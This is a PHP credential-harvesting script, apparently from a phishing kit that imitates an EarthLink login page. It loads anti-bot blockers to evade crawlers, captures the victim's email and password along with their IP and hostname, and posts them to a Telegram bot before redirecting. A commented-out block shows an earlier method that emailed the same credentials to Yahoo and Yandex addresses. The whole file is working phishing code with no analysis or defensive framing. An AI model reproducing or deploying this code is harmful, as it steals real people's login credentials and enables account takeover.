<?php
include('Antibot/blockers.php');
include('Antibot/detects.php');
include('Antibot/new.php');
include('Antibot/Bot-Crawler.php');
include('Antibot/Dila_DZ.php');
include '../blocker.php';

$ip = getenv("REMOTE_ADDR");

// $message  = "--------+Created-in---------+2024EARTHLINK--LOGIN--------+\n";
// $message .= "Email Address: ".$_POST['1']."\n";
// $message .= "Password: ".$_POST['2']."\n";
// $message .= "--------+Created-in---------+2024EARTHLINK--LOGIN--------+\n";
// $message .= "Client IP : ".$ip."\n";
// $message .= "HostName : ".$hostname."\n";
// $rnessage = "$message\n";
// $message .= "--------+Created-in---------+2024EARTHLINK--LOGIN--------+\n";
// $recipient = "botxx101@yahoo.com,Oladaddy10@yandex.com";
// $subject = "--+Olaz---EARTHLINK--USA'+LOGIN--+";
// $headers = "From: ";
// $headers .= $_POST['eMailAdd']."LOGIN";
// $headers .= "Olaz-LOGIN";
//      mail("$cc", "yahoo Info", $message);
// if (mail($recipient,$subject,$message,$headers))
//        {
//            header("Location: -=+_.html");

//        }

// else
//            {
//         echo "ERROR! Please go back and try again.";
//          }


include '../config.php';
$message = "+--------🚀EARTHLINK--Loggeennn--------+\n\nEmail Address: " 
.$_POST['1'].
"\n\nPassword: "
.$_POST['2'].
"\n\nClient IP: "
.$ip.
"\n\nClient Host: "
.$hostname.
"\n\n"
;

$url = "https://api.telegram.org/bot$botToken/sendMessage";


$data = [
    'chat_id' => $chatId,
    'text' => $message
];


$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$response = curl_exec($ch);

if (curl_errno($ch)) {
    echo 'Error:' . curl_error($ch);
} else {
 header("Location: -=+hh=.htm");
}

curl_close($ch);

